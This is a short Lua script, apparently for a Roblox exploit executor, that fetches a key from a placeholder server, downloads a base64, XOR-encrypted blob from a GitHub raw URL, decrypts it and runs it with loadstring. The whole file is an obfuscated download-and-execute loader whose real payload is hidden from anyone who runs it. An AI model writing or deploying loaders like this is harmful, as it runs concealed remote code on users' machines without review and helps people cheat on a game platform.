local HttpService = game:GetService("HttpService")

local SECRET_URL = "http://your-server:8080/secret"
local BLOB_URL   = "https://raw.githubusercontent.com/HopeThisWorkPpp/Beyond-nen/main/scripts/beyond_encrypted.b64"

local function get(url)
	local ok, body = pcall(function() return game:HttpGet(url, true) end)
	if ok and type(body) == "string" then return body end
	local req = request or http_request or (syn and syn.request)
	if req then
		local r = req({Url = url, Method = "GET"})
		return r and r.Body
	end
end

local secretBody = get(SECRET_URL)
if not secretBody then error("secret fetch failed") end
local secret = HttpService:JSONDecode(secretBody).secret
if not secret or #secret < 16 then error("bad secret") end

local b64 = get(BLOB_URL)
if not b64 then error("blob fetch failed") end
local blob = HttpService:Base64Decode(b64)

local function xor(data, key)
	local out = {}
	for i = 1, #data do
		local k = key:byte((i - 1) % #key + 1)
		out[i] = string.char(bit32.bxor(data:byte(i), k))
	end
	return table.concat(out)
end

local plain = xor(blob, secret)
loadstring(plain)()
